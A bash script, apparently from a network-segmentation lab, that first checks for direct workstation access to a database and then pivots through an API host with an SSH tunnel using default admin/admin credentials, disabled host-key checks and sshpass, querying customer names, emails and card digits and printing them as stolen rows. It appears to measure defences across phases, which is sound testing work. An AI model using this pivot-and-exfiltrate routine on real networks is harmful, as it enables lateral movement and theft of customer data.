#!/usr/bin/env bash
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
. "$HERE/common.sh"

WS=ws
API_IP=10.0.2.10
DB_IP=10.0.3.10
SSH_USER="${SSH_USER:-admin}"
SSH_PASS="${SSH_PASS:-admin}"
LPORT=5433

SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5"

echo "S2 - direct access to the database (pivot.sh), phase ${PHASE}"
if reachable "$WS" "$DB_IP" 5432; then
  echo "  the workstation reached ${DB_IP}:5432 directly (perimeter broken)"
  S2_DIRECT=true
else
  echo "  DROP (F6): the perimeter holds, ${DB_IP}:5432 is not reachable from the front subnet"
  S2_DIRECT=false
fi

echo
echo "S3 - pivot through the API host, phase ${PHASE}"
echo "  opening an SSH tunnel: ${WS} local ${LPORT} -> ${DB_IP}:5432 via ${API_IP} (F4)"

in_node "$WS" pkill -f "ssh.*-L ${LPORT}:" >/dev/null 2>&1 || true

in_node "$WS" sh -c \
  "sshpass -p '${SSH_PASS}' ssh ${SSH_OPTS} -f -N -L ${LPORT}:${DB_IP}:5432 ${SSH_USER}@${API_IP}" \
  >/dev/null 2>&1

TUNNEL_UP=false
for _ in 1 2 3 4 5; do
  if in_node "$WS" sh -c "nc -w 2 127.0.0.1 ${LPORT} </dev/null" >/dev/null 2>&1; then
    TUNNEL_UP=true
    break
  fi
  sleep 1
done

ROWS=""
PIVOT_OK=false
if $TUNNEL_UP; then
  echo "  shell on the API host obtained with the weak lab credential (${SSH_USER}/${SSH_PASS})"
  echo "  querying PostgreSQL through the tunnel (the database sees the connection coming from the APP zone)"
  ROWS="$(in_node "$WS" sh -c \
    "PGPASSWORD=labpass psql -h 127.0.0.1 -p ${LPORT} -U labuser -d labdb -A -t -c 'SELECT full_name, email, card_last4 FROM customers;' 2>/dev/null")"
  if [ -n "$ROWS" ]; then
    PIVOT_OK=true
    echo
    echo "  stolen rows (customers table, cleartext):"
    printf '%s\n' "$ROWS" | sed 's/^/    /'
  else
    echo "  tunnel open but the query returned nothing"
  fi
else
  echo "  could not establish the tunnel"
fi

in_node "$WS" pkill -f "ssh.*-L ${LPORT}:" >/dev/null 2>&1 || true

ROW_COUNT=0
[ -n "$ROWS" ] && ROW_COUNT="$(printf '%s\n' "$ROWS" | grep -c .)"

echo
if ! $S2_DIRECT && $PIVOT_OK; then
  echo "Expected baseline result: the direct path is blocked, the pivot through the API reaches the database."
fi

write_metric "{
  \"scenario\": \"S3\",
  \"name\": \"pivot\",
  \"phase\": \"${PHASE}\",
  \"direct_db_access\": ${S2_DIRECT},
  \"tunnel_established\": ${TUNNEL_UP},
  \"rows_exfiltrated\": ${ROW_COUNT},
  \"success\": ${PIVOT_OK}
}" "pivot_${PHASE}.json"
